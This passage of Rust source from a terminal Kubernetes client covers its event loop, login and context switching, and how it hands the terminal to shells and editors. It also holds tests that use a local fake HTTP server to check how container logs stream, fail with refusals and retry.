            Msg::LoginOpened(epoch)
        } else {
            Msg::LoginGone(epoch)
        });
    });
}

// False when the login program cannot be allowed to run. It writes a file, so not on the event loop.
fn open_login(cluster: &Cluster) -> bool {
    cluster
        .login
        .as_ref()
        .is_none_or(|gate| gate.open().is_ok())
}

// A key asked for what comes next, so a program that gave no login before may run once more.
async fn open_for_key(cluster: Arc<Cluster>) {
    // When it fails, the read or the check says that there is no login.
    let _ = tokio::task::spawn_blocking(move || open_login(&cluster)).await;
}

fn close_login(session: &Session) {
    if let Some(gate) = session.cluster().login.clone() {
        session.runtime.spawn_blocking(move || gate.close());
    }
}

fn watch_again(app: &mut App, session: &Session) {
    session.login_opening.set(None);
    app.login_lost = false;
    app.login_wait = true;
    lock(&session.kind_in_vain).went_well();
    let namespace = app.fallback.as_ref().map(|f| f.namespace.as_str());
    start_watchers(session, namespace);
    stop_follow(session);
    renew_view(app);
}

// `apply_msg`, and whether it says that a login is needed.
fn take_msg(app: &mut App, session: &Session, msg: Msg) -> bool {
    // One of the old watches since `r` must not close what `r` opens.
    let is_old = session.login_opening.get() == Some(session.epoch.get());
    let lost = watch_failure(app, session, &msg)
        .filter(|f| !is_old && f.waits_for_login())
        .map(|f| f.kind.clone());
    let stale = apply_msg(app, session, msg);
    if let Some(kind) = lost {
        if kind == k8s::ApiFailure::LoginRefused {
            session.cluster().refused.store(true, Ordering::Relaxed);
        }
        lose_login(app);
        close_login(session);
    }
    stale
}

fn of_left_context(session: &Session, msg: &Msg) -> bool {
    let (Msg::Nodes(epoch, _)
    | Msg::Pods(epoch, _)
    | Msg::Events(epoch, _)
    | Msg::Creates(epoch, _)
    | Msg::Jobs(epoch, _)
    | Msg::Hpas(epoch, _)
    | Msg::Loaded(epoch, _)
    | Msg::Connected(epoch, _)
    | Msg::LoginWait(epoch)
    | Msg::LoginOpened(epoch)
    | Msg::LoginGone(epoch)
    | Msg::Retry(epoch)
    | Msg::Version(epoch, _)
    | Msg::VersionRetry(epoch)
    | Msg::Namespaces(epoch, _)) = msg
    else {
        return false;
    };
    *epoch != session.epoch.get()
}

fn on_mark_changed(app: &mut App, session: &Session, marks: Marks, error: Option<String>) {
    session.marks_pending.update(|n| n.saturating_sub(1));
    apply_mark_change(app, marks, error);
}

fn on_files_changed(
    app: &mut App,
    session: &Session,
    marks: Marks,
    error: Option<String>,
    read: impl FnOnce() -> (OwnContexts, Listed) + Send + 'static,
) {
    session.marks_pending.update(|n| n.saturating_sub(1));
    apply_files_change(app, marks, error);
    if app.contexts.is_some() || app.contexts_loading {
        read_contexts(session, read);
    }
}

fn on_file_added(
    app: &mut App,
    session: &Session,
    (path, marks, error): (&Path, Marks, Option<String>),
    read: impl FnOnce() -> (OwnContexts, Listed) + Send + 'static,
) {
    session.marks_pending.update(|n| n.saturating_sub(1));
    let is_added = error.is_none();
    apply_file_added(app, path, marks, error);
    if is_added && (app.contexts.is_some() || app.contexts_loading) {
        read_contexts(session, read);
    }
}

// Of the context picker and the files it changes.
fn apply_picker_msg(app: &mut App, session: &Session, msg: Msg) {
    match msg {
        Msg::Contexts(own, added) if app.contexts_loading || app.contexts.is_some() => {
            open_contexts(app, own, added, &*session.target.borrow());
        }
        Msg::Marks(marks) => apply_marks(app, marks),
        Msg::MarkChanged(marks, error) => on_mark_changed(app, session, marks, error),
        Msg::FilesChanged(marks, error) => {
            on_files_changed(app, session, marks, error, read_all_contexts);
        }
        Msg::FileLooked(id, path, logins) => {
            apply_looked(app, id, &path, logins);
            start_file_request(app, session);
        }
        Msg::FileAdded(path, marks, error) => {
            on_file_added(app, session, (&path, marks, error), read_all_contexts);
        }
        _ => {}
    }
}

// In a window that is too small nobody sees what a key does: only those that leave work.
fn is_unseen(app: &App, msg: &Msg) -> bool {
    // Before the first draw the size is not known.
    if app.width == 0 || ui::fits(app.width, app.height) {
        return false;
    }
    let Msg::Terminal(Event::Key(key)) = msg else {
        return true;
    };
    let leaves = match key.code {
        KeyCode::Esc => true,
        KeyCode::Char('c') => key.modifiers.contains(KeyModifiers::CONTROL),
        KeyCode::Char('q') => app::q_quits(app),
        _ => false,
    };
    !leaves
}

/// Applies one message; true when the Problems list must be recomputed.
fn apply_msg(app: &mut App, session: &Session, msg: Msg) -> bool {
    match msg {
        Msg::Terminal(Event::Key(_) | Event::Paste(_)) if is_unseen(app, &msg) => {}
        Msg::Terminal(Event::Key(key)) => apply_key(app, session, key),
        Msg::Terminal(Event::Paste(text)) => handle_paste(app, &text),
        _ if of_left_context(session, &msg) => {}
        Msg::Nodes(..)
        | Msg::Pods(..)
        | Msg::Events(..)
        | Msg::Creates(..)
        | Msg::Jobs(..)
        | Msg::Hpas(..) => {
            apply_store_msg(app, msg);
            return true;
        }
        Msg::Loaded(_, result) => on_loaded(app, session, *result),
        Msg::LoginWait(_) => app.login_wait = true,
        Msg::LoginOpened(_) => watch_again(app, session),
        Msg::LoginGone(_) => app.switch_request = Some(retry_target(session)),
        Msg::Connected(_, result) => on_connected(app, session, *result),
        Msg::LogSignal(..) | Msg::LogOver(..) | Msg::LogEnd(..) => apply_log_msg(app, session, msg),
        Msg::Describe(id, event) => apply_describe(app, id, event),
        Msg::Yaml(id, update) => apply_yaml(app, id, *update),
        Msg::Owner(id, owner) => apply_owner(app, id, owner),
        Msg::Standing(id, standing) => apply_standing(app, id, standing),
        Msg::CurrentPods(id, now) => apply_current_pods(app, id, now),
        Msg::Follow(id, update) => apply_followed(app, id, *update),
        Msg::Op(id, answer) => on_op(app, session, id, *answer),
        Msg::Kind(id, update) => on_kind_update(app, session, id, *update),
        Msg::KindRetry(id) => retry_kind(app, id),
        Msg::Report(id, update) => apply_reports(app, id, update),
        Msg::Retry(_) if wants_retry(app, true) => begin_attempt(session),
        Msg::Version(_, version) => on_version(app, session, version),
        Msg::VersionRetry(_) => retry_version(app),
        Msg::Namespaces(_, names) => apply_namespaces(app, names),
        Msg::Stop => app.quit = true,
        Msg::Draft(id, draft) => on_draft(app, session, id, draft),
        Msg::Edited(epoch, over) => edit_over(app, over.0, epoch == session.epoch.get(), over.1),
        Msg::ShellOver(id, mark, text, lost) => {
            on_shell_over(app, session, id, (mark, &text), lost);
        }
        Msg::ForwardOver(..) | Msg::ForwardFailed(..) => on_forward(app, session, msg),
        Msg::Contexts(..)
        | Msg::Marks(..)
        | Msg::MarkChanged(..)
        | Msg::FilesChanged(..)
        | Msg::FileLooked(..)
        | Msg::FileAdded(..) => apply_picker_msg(app, session, msg),
        Msg::Retry(_) | Msg::Shell | Msg::Terminal(_) => {}
    }
    false
}

// Whether the window is large enough to show it. ratatui asks for the size again, so a window that
// changed in between does not count: its resize event brings the next draw.
fn draw_frame<B: Backend>(terminal: &mut Terminal<B>, app: &mut App) -> Result<bool, B::Error> {
    let size = terminal.size()?;
    (app.width, app.height) = (size.width, size.height);
    let fits = ui::fits(app.width, app.height);
    if let Some((total, room)) = ui::question_rows(app, size).filter(|_| fits) {
        fit_question(app, total, room);
    }
    let drawn = terminal.draw(|frame| ui::draw(frame, app))?.area.as_size();
    let fits = fits && drawn == size;
    saw_confirm(app, fits);
    saw_question(app, fits);
    saw_status(app, fits);
    Ok(fits)
}

fn run(
    terminal: &mut DefaultTerminal,
    app: &mut App,
    session: &Session,
    rx: &mpsc::Receiver<Msg>,
) -> std::io::Result<()> {
    let mut reader = spawn_terminal_reader(session.tx.clone());
    let mut script = std::env::var_os("K8RS_TEST_HAND_OVER");
    while !app.quit {
        app.now = Timestamp::now();
        if draw_frame(terminal, app)? {
            forget_shown_op(session);
        }
        if script.is_none() {
            panic_for_test("K8RS_TEST_PANIC");
        }
        // Blocks until a key, a resize or a cluster change, or until the next finding is due:
        // no frame rate, no CPU use while idle. Whatever is queued is applied before the next draw.
        let wake = wake_for(app, session);
        let first = match wait(rx, wake) {
            Wait::Closed => break,
            Wait::Woke => None,
            Wait::Msg(msg) => Some(msg),
        };
        // A key counts from when it came, not from the last draw.
        app.now = Timestamp::now();
        let waiting = hand_over_for_test(terminal, &mut reader, rx, &mut script)?;
        let mut problems_stale = first.is_none();
        for msg in first.into_iter().chain(waiting).chain(rx.try_iter()) {
            problems_stale |= take_msg(app, session, msg);
        }
        settle(app, session, problems_stale);
        send_copy(app, &mut std::io::stdout());
        give_shell(terminal, &mut reader, app, session, rx)?;
        give_editor(terminal, &mut reader, app, session, rx)?;
    }
    Ok(())
}

// After every batch of messages: what follows from them, and the requests they made.
fn settle(app: &mut App, session: &Session, problems_stale: bool) {
    if problems_stale {
        refresh_problems(app, Timestamp::now());
    }
    refresh_follow(app);
    refresh_forwards(app);
    refresh_reports(app);
    // A whole switch: the kubeconfig may mean another cluster by now, so no unlocked write may stay.
    let asked = app.login_request || app.retry_now;
    // Not while the next connection is awaited: that would end the login the user is in.
    // `failure` is only of a first load: its cure may be a line in the kubeconfig.
    let is_anew = session.connected.get()
        && (app.failure.is_some()
            || session.cluster().refused.load(Ordering::Relaxed)
            || is_token_refused(app));
    if asked && is_anew {
        app.switch_request.get_or_insert(retry_target(session));
    }
    if let Some(context) = app.switch_request.take() {
        switch_context(app, session, context);
    }
    end_left_shells(session);
    if wants_retry(app, false) {
        begin_attempt(session);
    }
    start_requests(app, session);
}

fn is_left(session: &Session, id: u64) -> bool {
    id <= session.left_dialog.load(Ordering::SeqCst)
}

// Their dialog is gone, so they would take the terminal unannounced.
fn end_left_shells(session: &Session) {
    let left: Vec<_> = lock(&session.shells)
        .extract_if(.., |(id, _)| is_left(session, *id))
        .collect();
    for (id, shell) in left {
        begin_end(session, (id, shell.op.clone()), async move {
            shell.give_up(&End::ContextLeft).await
        });
    }
}

// On the way out `leave_ops` ends them. One of a left context may connect after `end_left_shells`
// has looked; it is ended the next time.
fn next_shell(app: &App, session: &Session) -> Option<(u64, Shell)> {
    let mut shells = lock(&session.shells);
    let at = shells.iter().position(|(id, _)| !is_left(session, *id))?;
    (!app.quit).then(|| shells.remove(at))
}

// At once when a shell waits: its message was read while another program had the terminal.
fn wake_for(app: &App, session: &Session) -> Option<Duration> {
    if lock(&session.shells).is_empty() {
        wake_in(app, Timestamp::now())
    } else {
        Some(Duration::ZERO)
    }
}

// The shell that waits longest for the terminal, if there is one and k8rs is not on its way out.
fn give_shell(
    terminal: &mut DefaultTerminal,
    reader: &mut TerminalReader,
    app: &mut App,
    session: &Session,
    rx: &mpsc::Receiver<Msg>,
) -> std::io::Result<()> {
    let mut shell = next_shell(app, session);
    if shell.is_none() {
        return Ok(());
    }
    let ran = hand_over(terminal, reader, rx, |waiting| match shell.take() {
        Some(shell) => in_shell(app, session, rx, waiting, shell),
        None => Ok(()),
    });
    let ran = match ran {
        Ok(ran) => ran,
        // k8rs ends with this error, and `leave_ops` ends a shell that did not run. `in_shell` may
        // have put it back already.
        Err(err) => {
            lock(&session.shells).extend(shell);
            return Err(err);
        }
    };
    if let Some((id, shell)) = shell {
        begin_end(session, (id, shell.op.clone()), async {
            shell.give_up(&End::HalfKey).await
        });
    }
    ran.unwrap_or(Ok(()))
}

fn take_draft(app: &mut App, session: &Session) -> Option<(EditStart, Draft)> {
    let (id, start, draft) = session.draft.take()?;
    (takes_draft(app, id) && !app.quit).then_some((start, draft))
}

// The edit that waits for the terminal, a new one or the text of the open dialog again. Dropped when
// k8rs is on its way out.
fn give_editor(
    terminal: &mut DefaultTerminal,
    reader: &mut TerminalReader,
    app: &mut App,
    session: &Session,
    rx: &mpsc::Receiver<Msg>,
) -> std::io::Result<()> {
    let new = take_draft(app, session);
    let again = new.is_none();
    let Some((start, draft)) = new.or_else(|| take_again(app)) else {
        return Ok(());
    };
    let mut draft = Some(draft);
    session.alone.store(false, Ordering::SeqCst);
    let ran = hand_over(terminal, reader, rx, |waiting| match draft.take() {
        Some(draft) => in_editor(app, session, rx, waiting, (start, draft, again)),
        None => Ok(()),
    });
    session.alone.store(true, Ordering::SeqCst);
    ran?.unwrap_or_else(|| {
        if let Some(draft) = draft.filter(|_| again) {
            give_back(app, draft);
        }
        edit_refused(app, HALF_KEY);
        Ok(())
    })
}

fn in_editor(
    app: &mut App,
    session: &Session,
    rx: &mpsc::Receiver<Msg>,
    waiting: Vec<Msg>,
    (start, draft, again): (EditStart, Draft, bool),
) -> std::io::Result<()> {
    let mode = tty::mode();
    let (halt, stop) = watch::channel(false);
    let (tx, epoch) = (session.tx.clone(), session.epoch.get());
    let running = session.runtime.spawn(edited(draft, again, stop));
    session.runtime.spawn(async move {
        // Also after a panic, or `run_unseen` would wait for nothing.
        let crashed = |_| {
            Some(Ended {
                draft: None,
                object: Err(edit::CRASHED.into()),
            })
        };
        let ended = running.await.unwrap_or_else(crashed);
        let _ = tx.send(Msg::Edited(epoch, Box::new((start, ended))));
    });
    let is_over = |msg: &Msg| matches!(msg, Msg::Edited(..));
    run_unseen(app, session, (rx, waiting), &halt, is_over);
    if mode.is_some_and(|mode| tty::set_mode(&mode).is_err()) {
        edit_refused(app, MODE_LOST);
    }
    tty::reset()
}

fn in_shell(
    app: &mut App,
    session: &Session,
    rx: &mpsc::Receiver<Msg>,
    waiting: Vec<Msg>,
    (id, mut shell): (u64, Shell),
) -> std::io::Result<()> {
    let Ok(keys) = tty::keys() else {
        begin_end(session, (id, shell.op.clone()), async {
            shell.give_up(&End::NotOpened).await
        });
        return Ok(());
    };
    if let Err(err) = enable_raw_mode() {
        lock(&session.shells).push((id, shell));
        return Err(err);
    }
    let (halt, stop) = watch::channel(false);
    begin_end(session, (id, shell.op.clone()), async move {
        let end = shell.run(keys, tokio::io::stdout(), stop).await;
        shell.end(&end)
    });
    run_unseen(app, session, (rx, waiting), &halt, |msg| is_end_of(msg, id));
    tty::reset()
}

// Not of one before it, whose end may still be on its way.
fn is_end_of(msg: &Msg, id: u64) -> bool {
    matches!(msg, Msg::ShellOver(over, ..) if *over == id)
}

// The event loop while another program has the terminal: nothing is drawn and no key is read, but
// the watches go on and SIGTERM ends the program. On the way out it waits no longer than leaving does.
fn run_unseen(
    app: &mut App,
    session: &Session,
    (rx, mut batch): (&mpsc::Receiver<Msg>, Vec<Msg>),
    halt: &watch::Sender<bool>,
    is_over: impl Fn(&Msg) -> bool,
) {
    let mut leave_by = None;
    loop {
        let mut over = false;
        let mut stale = batch.is_empty();
        for msg in batch.into_iter().chain(rx.try_iter()) {
            over |= is_over(&msg);
            stale |= take_msg(app, session, msg);
        }
        settle(app, session, stale);
        if app.quit {
            halt.send_replace(true);
            leave_by.get_or_insert_with(|| Instant::now() + OP_EXIT_LIMIT);
        }
        let left = leave_by.map(|by| by.saturating_duration_since(Instant::now()));
        if over || left == Some(Duration::ZERO) {
            break;
        }
        let wake = wake_in(app, Timestamp::now());
        batch = match wait(rx, wake.into_iter().chain(left).min()) {
            Wait::Closed => break,
            Wait::Woke => Vec::new(),
            Wait::Msg(msg) => vec![msg],
        };
    }
}

struct TerminalReader {
    tx: mpsc::Sender<Msg>,
    state: Arc<AtomicU8>,
    // Closes when the thread is over.
    over: mpsc::Receiver<()>,
}

const READING: u8 = 0;
const STOPPING: u8 = 1;
const STOPPED: u8 = 2;

// Whether the state was `from` and is `to` now.
fn moves(state: &AtomicU8, from: u8, to: u8) -> bool {
    let order = Ordering::SeqCst;
    state.compare_exchange(from, to, order, order).is_ok()
}

fn spawn_terminal_reader(tx: mpsc::Sender<Msg>) -> TerminalReader {
    let state = Arc::new(AtomicU8::new(READING));
    let (alive, over) = mpsc::channel();
    let reader = TerminalReader {
        tx: tx.clone(),
        state: state.clone(),
        over,
    };
    thread::spawn(move || {
        let _alive: mpsc::Sender<()> = alive;
        let pass_on = || event::read().is_ok_and(|event| tx.send(Msg::Terminal(event)).is_ok());
        loop {
            if state.load(Ordering::SeqCst) == STOPPING {
                // crossterm keeps what it has read for the next reader, long after the hand-over.
                while let Ok(true) = event::poll(Duration::ZERO) {
                    if !pass_on() {
                        return;
                    }
                }
                if moves(&state, STOPPING, STOPPED) {
                    return;
                }
            }
            if !pass_on() {
                return;
            }
        }
    });
    reader
}

impl TerminalReader {
    // `event::read` has no way to be cancelled, but it returns on SIGWINCH (decision 018). Sent
    // again while the thread runs: crossterm drops a signal that comes together with a key.
    // False: after half a key sequence crossterm waits in a read that no signal ends. The thread
    // then goes on reading for k8rs, so there is never a second one that shares the keys with it.
    fn stop(&self) -> std::io::Result<bool> {
        moves(&self.state, READING, STOPPING);
        for _ in 0..READER_STOP_TRIES {
            raise(SIGWINCH)?;
            if self.over.recv_timeout(READER_STOP_WAIT) == Err(RecvTimeoutError::Disconnected) {
                return Ok(true);
            }
        }
        if moves(&self.state, STOPPING, READING) {
            return Ok(false);
        }
        // It saw the stop in the last moment and reads no more.
        let _ = self.over.recv();
        Ok(true)
    }
}

fn start_requests(app: &mut App, session: &Session) {
    refresh_owner(app);
    drop_requests_until_connected(app, session);
    if std::mem::take(&mut app.login_request) {
        begin_login(session);
    }
    if std::mem::take(&mut app.nodes_request) {
        let namespace = app.fallback.as_ref().map(|f| f.namespace.as_str());
        start_watchers(session, namespace);
    }
    if std::mem::take(&mut app.relist) {
        session.relist.send_replace(());
    }
    if let Some(request) = app.log_request.take() {
        begin_log(session, request);
    }
    sync_log(app, session);
    if let Some(request) = app.describe_request.take() {
        begin_describe(session, request);
    }
    sync_describe(app, session);
    if let Some(request) = app.yaml_request.take() {
        begin_yaml(session, request);
    }
    sync_yaml(app, session);
    if let Some(request) = app.owner_request.take() {
        begin_owner(session, request);
    }
    if let Some(request) = app.scale_request.take() {
        begin_current_pods(app, session, request);
    }
    if let Some(request) = app.edit_request.take() {
        begin_edit(app, session, request);
    }
    start_ops(app, session);
    for (id, end) in std::mem::take(&mut app.forward_ends) {
        end_forwards(session, Some(id), end);
    }
    sync_follow(app, session);
    if let Some(request) = app.kind_request.take() {
        begin_kind(session, request);
    }
    sync_kind(app, session);
    if let Some(request) = app.report_request.take() {
        begin_reports(session, request);
    }
    sync_reports(app, session);
    if std::mem::take(&mut app.version_request) {
        begin_version(session);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::app::{give_ops, give_ops_at, give_ops_with, give_ops_with_log, has_ops};
    use crate::drain::PodRef;
    use crate::forward::tests::{comes_free, free_port, is_free};
    use crate::k8s::KindLoaded;
    use crate::ops::tests::{clean, outcomes, scratch};
    use crate::shell::tests::{
        CONNECTS, Pod as FakePod, keys, op as shell_op, open_deaf, open_deaf_on_slow_disk,
        open_on_slow_disk, pod,
    };
    use k8s_openapi::serde_json;
    use ratatui::crossterm::event::{KeyCode, KeyModifiers};

    fn args(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    fn run(flavour: Option<Flavour>, context: Option<&str>) -> Command {
        Command::Run(Options {
            flavour,
            context: context.map(str::to_owned),
            read_only: false,
        })
    }

    fn session() -> Session {
        let runtime = Runtime::new().unwrap();
        let client = {
            let _guard = runtime.enter();
            let config = kube::Config::new("http://127.0.0.1:1".parse().unwrap());
            kube::Client::try_from(config).unwrap()
        };
        let cluster = Cluster {
            client: client.clone(),
            shell_client: client.clone(),
            watch_client: client,
            context: ContextId::default(),
            server: String::new(),
            namespace: String::new(),
            certs: Vec::new(),
            name_clash: false,
            off_current: false,
            login: None,
            refused: AtomicBool::new(false),
        };
        Session {
            target: RefCell::default(),
            added: AddedFiles::new(None, None),
            runtime,
            cluster: RefCell::new(Arc::new(cluster)),
            epoch: Cell::new(0),
            left_dialog: Arc::default(),
            connected: Cell::new(true),
            tx: mpsc::channel().0,
            watch_tasks: RefCell::new(Vec::new()),
            connect_task: RefCell::new(None),
            logins: RefCell::default(),
            relist: watch::channel(()).0,
            marks: mpsc::channel().0,
            marks_pending: Cell::new(0),
            contexts_read: Arc::default(),
            log_task: RefCell::new(None),
            describe_task: RefCell::new(None),
            yaml_task: RefCell::new(None),
            kind_task: RefCell::new(None),
            kind_in_vain: InVainOf::default(),
            report_task: RefCell::new(None),
            version_task: RefCell::new(None),
            follow_task: RefCell::new(None),
            op_tasks: RefCell::new(Vec::new()),
            unanswered: RefCell::default(),
            shells: Arc::default(),
            draft: RefCell::default(),
            alone: Arc::new(AtomicBool::new(true)),
            forwards: Arc::default(),
            login_opening: Cell::new(None),
        }
    }

    fn cluster(session: &Session, name_clash: bool) -> Cluster {
        let client = session.cluster().client.clone();
        Cluster {
            client: client.clone(),
            shell_client: client.clone(),
            watch_client: client,
            context: ContextId::default(),
            server: String::new(),
            namespace: String::new(),
            certs: Vec::new(),
            name_clash,
            off_current: false,
            login: None,
            refused: AtomicBool::new(false),
        }
    }

    fn key(code: KeyCode, modifiers: KeyModifiers) -> Msg {
        Msg::Terminal(Event::Key(KeyEvent::new(code, modifiers)))
    }

    use std::io::Read;
    use std::sync::Barrier;

    // `log_server` closes after one answer: without the header the client may send its next request
    // on that connection, and it is lost.
    const LOG_OPEN: &str =
        "HTTP/1.1 200 OK\r\nconnection: close\r\ntransfer-encoding: chunked\r\n\r\n";
    const LOG_OVER: &str = "0\r\n\r\n";

    fn chunk(text: &str) -> String {
        format!("{:x}\r\n{text}\r\n", text.len())
    }

    // Each connection on a thread of its own: `answer` gets its request line.
    fn log_server(
        answer: impl Fn(&str, &mut std::net::TcpStream) + Send + Sync + 'static,
    ) -> (String, mpsc::Receiver<String>) {
        use std::io::{BufRead, BufReader};
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        let (tx, rx) = mpsc::channel();
        let answer = Arc::new(answer);
        thread::spawn(move || {
            for stream in listener.incoming() {
                let (mut stream, tx, answer) = (stream.unwrap(), tx.clone(), answer.clone());
                thread::spawn(move || {
                    let lines = BufReader::new(stream.try_clone().unwrap()).lines();
                    let head: Vec<String> = lines
                        .map_while(Result::ok)
                        .take_while(|l| !l.is_empty())
                        .collect();
                    let _ = tx.send(head[0].clone());
                    answer(&head[0], &mut stream);
                });
            }
        });
        (url, rx)
    }

    // All containers of a pod picked in the log view, with the reads of it begun.
    fn all_logs(url: &str, containers: &[&str]) -> (App, Session, mpsc::Receiver<Msg>) {
        all_logs_with(kube::Config::new(url.parse().unwrap()), containers)
    }

    fn all_logs_with(
        config: kube::Config,
        containers: &[&str],
    ) -> (App, Session, mpsc::Receiver<Msg>) {
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let client = {
            let _guard = session.runtime.enter();
            kube::Client::try_from(config).unwrap()
        };
        let mut to = cluster(&session, false);
        (to.client, to.watch_client) = (client.clone(), client);
        session.cluster.replace(Arc::new(to));
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        let pod = k8s::pod_of(containers);
        app.tab = app::Tab::Pods;
        app.pods = vec![k8s::PodRow::from(&pod)];
        app.pod_objs = vec![pod];
        for code in ['l', 'c', 'g'].map(KeyCode::Char) {
            handle_key(&mut app, KeyEvent::from(code));
        }
        handle_key(&mut app, KeyEvent::from(KeyCode::Enter));
        start_requests(&mut app, &session);
        (app, session, rx)
    }

    // Takes messages until the view is as wanted.
    fn until(
        (app, session, rx): &mut (App, Session, mpsc::Receiver<Msg>),
        wanted: impl Fn(&app::LogView) -> bool,
    ) {
        while !wanted(app.log.as_ref().unwrap()) {
            let msg = rx.recv_timeout(Duration::from_secs(5)).expect("a message");
            apply_log_msg(app, session, msg);
        }
    }

    fn has_line(view: &app::LogView, wanted: &str) -> bool {
        matches!(&view.state, app::LogState::Ready(b) if b.lines().iter().any(|l| l == wanted))
    }

    const FOLLOWED: [&str; 3] = ["init setup 0", "web run", "sidecar run"];

    #[test]
    fn all_containers_are_asked_for_with_their_share_of_the_buffer() {
        let (url, asked) = log_server(|_, stream| {
            let _ = write!(stream, "{LOG_OPEN}{LOG_OVER}");
        });
        let six = ["init a 0", "b run", "c run", "d run", "e run", "f run"];
        let (mut app, session, _rx) = all_logs(&url, &six);
        let read = |window: Option<&str>| {
            let next = || {
                asked
                    .recv_timeout(Duration::from_secs(5))
                    .expect("a request")
            };
            let mut requests: Vec<String> = (0..6).map(|_| next()).collect();
            requests.sort_by_key(|r| r.split_once("container=").unwrap().1.to_owned());
            for (request, name) in requests.iter().zip(["a", "b", "c", "d", "e", "f"]) {
                assert!(request.contains(&format!("container={name}&")), "{request}");
                assert!(request.contains("tailLines=833"), "{request}");
                assert_eq!(request.contains("follow=true"), name != "a", "{request}");
                match window {
                    Some(window) => assert!(request.contains(window), "{request}"),
                    None => assert!(!request.contains("since"), "{request}"),
                }
            }
        };
        read(None);
        handle_key(&mut app, KeyEvent::from(KeyCode::Char('S')));
        start_requests(&mut app, &session);
        read(Some("sinceSeconds=300"));
    }

    fn refuse(stream: &mut std::net::TcpStream, code: u16) {
        let body = format!(
            r#"{{"kind":"Status","apiVersion":"v1","status":"Failure","message":"no\u001b more","reason":"X","code":{code}}}"#
        );
        let _ = write!(
            stream,
            "HTTP/1.1 {code} X\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
            body.len()
        );
    }

    fn text_of(app: &App) -> String {
        drawn(app).content().iter().map(|c| c.symbol()).collect()
    }

    #[test]
    fn a_denied_container_is_named_while_the_lines_of_the_others_still_come() {
        let (url, _asked) = log_server(|request, stream| {
            if request.contains("container=web") {
                return refuse(stream, 403);
            }
            let _ = write!(stream, "{LOG_OPEN}{}", chunk("first\n"));
            thread::sleep(Duration::from_millis(300));
            let late = if request.contains("sidecar") {
                "late s\n"
            } else {
                "late a\n"
            };
            let _ = write!(stream, "{}", chunk(late));
            let _ = stream.read(&mut [0]);
        });
        let mut all = all_logs(&url, &["web run", "sidecar run", "agent run"]);
        all.0.overview = Some(loaded_in("lab").overview);
        (all.0.width, all.0.height) = (120, 36);
        until(&mut all, |v| {
            let failed = matches!(v.state, app::LogState::Failed(_));
            failed || v.ended || (has_line(v, "late s") && has_line(v, "late a"))
        });
        let text = text_of(&all.0);
        let line = "── you may not read the log of web (get pods/log) · the others go on ──";
        assert!(
            text.contains(line),
            "no closing line that names web: {}",
            text.replace("  ", "")
        );
        assert!(
            text.contains("● following") && !text.contains("r resume"),
            "{text}"
        );
    }

    // How a followed log ends that was quiet for a while and is then answered with `code`.
    fn end_after_silence(code: u16) -> (String, bool) {
        let asked = std::sync::atomic::AtomicUsize::new(0);
        let (url, _asked) = log_server(move |request, stream| {
            if !request.contains("/log?") {
                let pod = k8s::pod_of(&["web run"]);
                let list = k8s_openapi::serde_json::json!({"metadata": {}, "items": [pod]});
                let list = list.to_string();
                let _ = write!(
                    stream,
                    "HTTP/1.1 200 OK\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{list}",
                    list.len()
                );
                return;
            }
            if asked.fetch_add(1, Ordering::Relaxed) == 0 {
                let _ = write!(stream, "{LOG_OPEN}{}", chunk("2026-12-29T10:15:03Z line\n"));
                let _ = stream.read(&mut [0]);
                return;
            }
            refuse(stream, code);
        });
        let mut config = kube::Config::new(url.parse().unwrap());
        (config.read_timeout, config.default_retry) = (Some(Duration::from_millis(500)), false);
        let mut one = all_logs_with(config, &["web run"]);
        until(&mut one, |v| v.ended);
        let (app, ..) = &one;
        let view = app.log.as_ref().unwrap();
        assert!(has_line(view, "line"));
        let reason = app::end_reason(app, view).unwrap();
        (reason.text(), reason.can_resume())
    }

    #[test]
    fn a_quiet_log_that_is_refused_when_opened_again_says_why() {
        let denied = "you may not read this log any more (get pods/log)";
        assert_eq!(end_after_silence(403), (denied.into(), false));
        assert_eq!(end_after_silence(503), ("no more".into(), true));
        assert_eq!(end_after_silence(401), ("no more".into(), true));
    }

    #[test]
    fn no_container_can_be_read_shows_the_failure_and_r_asks_for_all_again() {
        for (code, again) in [(403, false), (503, true)] {
            let (url, asked) = log_server(move |_, stream| refuse(stream, code));
            let mut config = kube::Config::new(url.parse().unwrap());
            config.default_retry = false;
            let mut all = all_logs_with(config, &FOLLOWED);
            all.0.overview = Some(loaded_in("lab").overview);
            (all.0.width, all.0.height) = (120, 36);
            until(&mut all, |v| matches!(v.state, app::LogState::Failed(_)));
            let (app, session, _) = &mut all;
            let text = text_of(app);
            assert_eq!(text.contains("r try again"), again, "{text}");
            assert_eq!(text.contains("get on pods/log in namespace lab"), !again);
            assert_eq!(asked.try_iter().count(), 3);
            handle_key(app, KeyEvent::from(KeyCode::Char('r')));
            assert_eq!(app.log_request.is_some(), again);
            start_requests(app, session);
            for _ in 0..if again { 3 } else { 0 } {
                asked
                    .recv_timeout(Duration::from_secs(5))
                    .expect("a request");
            }
        }
    }

    #[test]
    fn a_stream_that_breaks_leaves_the_others_going_and_r_reads_all_again() {
        let (gone, closed) = mpsc::channel();
        let all_asked = Barrier::new(3);
        let (url, _asked) = log_server(move |request, stream| {
            let _ = write!(stream, "{LOG_OPEN}{}", chunk("line\n"));
            all_asked.wait();
            if !request.contains("container=web") {
                thread::sleep(Duration::from_millis(100));
                let _ = write!(stream, "{}", chunk("after the break\n"));
                let _ = stream.read(&mut [0]);
                let _ = gone.send(());
            }
        });
        let count = |v: &app::LogView, wanted: &str| match &v.state {
            app::LogState::Ready(b) => b.lines().iter().filter(|l| *l == wanted).count(),
            _ => 0,
        };
        let mut all = all_logs(&url, &["web run", "sidecar run", "agent run"]);
        let broke = |v: &app::LogView| matches!(v.sources[0], app::SourceState::Failed(_));
        until(&mut all, |v| broke(v) && count(v, "after the break") == 2);
        let (app, session, _) = &mut all;
        let view = app.log.as_ref().unwrap();
        let old = view.id;
        assert!(!view.ended && count(view, "line") == 3);
        assert!(closed.try_recv().is_err());
        handle_key(app, KeyEvent::from(KeyCode::Char('r')));
        start_requests(app, session);
        let view = app.log.as_ref().unwrap();
        assert!(view.id != old && !view.has_lines());
        for _ in 0..2 {
            closed
                .recv_timeout(Duration::from_secs(5))
                .expect("the streams of the old read end");
        }
